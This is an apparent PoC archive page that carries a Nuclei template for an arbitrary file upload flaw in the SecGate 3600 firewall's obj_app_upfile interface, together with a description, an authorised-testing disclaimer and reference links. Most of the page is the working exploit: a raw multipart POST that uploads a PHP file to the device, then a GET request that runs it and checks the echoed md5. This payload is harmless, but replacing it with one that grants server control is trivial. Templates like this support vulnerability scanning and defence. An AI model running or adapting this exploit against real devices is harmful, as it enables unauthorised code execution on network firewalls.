---
title: 'secgate-3600-file-upload: SecGate 3600 Firewall obj_app_upfile - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SecGate 3600 Firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/secworld/secgate-3600-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/KeI0WKQF4P6ewBDQB4sZyu64kSYGC75veeGsvENNR5QxCML_hQ0WNEM5rmX0DMxnBke6uSVXnLNwVmUd_S2aAnulXvVVLYz_G2X7Y4eJ6XeNFYbXHplxQlpb4R_snv6fbWVa
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/secworld/secgate-3600-file-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload_28989
- https://s4e.io/tools/secgate-3600-firewall-arbitrary-file-upload
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/qianxin/qianxin-legendsec-SecGate-upload.yaml
- https://vuldb.com/vuln/259701
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_206.html
- https://github.com/hanc00l/some_nuclei_templates/blob/main/qax-SecGate-3600_upload_upfile.yaml
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E7%BD%91%E7%A5%9ESecGate3600%E9%98%B2%E7%81%AB%E5%A2%99obj_app_upfile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
---

# secgate-3600-file-upload: SecGate 3600 Firewall obj_app_upfile - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KeI0WKQF4P6ewBDQB4sZyu64kSYGC75veeGsvENNR5QxCML_hQ0WNEM5rmX0DMxnBke6uSVXnLNwVmUd_S2aAnulXvVVLYz_G2X7Y4eJ6XeNFYbXHplxQlpb4R_snv6fbWVa) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SecGate 3600 Firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file upload vulnerability in the obj_app_upfile interface of Internet SecGate 3600 firewall. An attacker can obtain server permissions by constructing a special request package.

## PoC

```yaml
id: secgate-3600-file-upload

info:
  name: SecGate 3600 Firewall obj_app_upfile - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    There is an arbitrary file upload vulnerability in the obj_app_upfile interface of Internet SecGate 3600 firewall. An attacker can obtain server permissions by constructing a special request package.
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-434
  metadata:
    verified: "true"
    max-request: 2
    fofa-query: fid="1Lh1LHi6yfkhiO83I59AYg=="
  tags: secgate,3600,firewall,file-upload,intrusive,vuln
variables:
  filename: "{{rand_base(6)}}"
  file-upload: "{{rand_base(5)}}"
  string: "secgate-3600-file-upload"

http:
  - raw:
      - |
        POST /?g=obj_app_upfile HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Accept-Encoding: gzip, deflate
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{string}}
        User-Agent: Mozilla/5.0 (compatible; MSIE 6.0; Windows NT 5.0; Trident/4.0)

        ------WebKitFormBoundary{{string}}
        Content-Disposition: form-data; name="MAX_FILE_SIZE"

        10000000
        ------WebKitFormBoundary{{string}}
        Content-Disposition: form-data; name="upfile"; filename="{{filename}}.php"
        Content-Type: text/plain

        <?php echo md5("{{string}}");unlink(__FILE__);?>

        ------WebKitFormBoundary{{string}}
        Content-Disposition: form-data; name="submit_post"

        obj_app_upfile
        ------WebKitFormBoundary{{string}}
        Content-Disposition: form-data; name="__hash__"

        0b9d6b1ab7479ab69d9f71b05e0e9445
        ------WebKitFormBoundary{{string}}--
      - |
        GET /attachements/{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(string)}}'
# digest: 4a0a0047304502204b9605882ea5bb3f7b38bf1403725a87fe220db743675e5bb85560003dd2a526022100b70c1b205956e99dc859fb089a7f3a5d65b07157e880cb63866fc02ec6e63f08:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_secgate-3600-file-upload-secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload.yaml`](../../pocs/2025/2025_secgate-3600-file-upload-secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/secworld/secgate-3600-file-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload_28989
- https://s4e.io/tools/secgate-3600-firewall-arbitrary-file-upload
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/qianxin/qianxin-legendsec-SecGate-upload.yaml
- https://vuldb.com/vuln/259701
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_206.html
- https://github.com/hanc00l/some_nuclei_templates/blob/main/qax-SecGate-3600_upload_upfile.yaml
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E7%BD%91%E7%A5%9ESecGate3600%E9%98%B2%E7%81%AB%E5%A2%99obj_app_upfile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
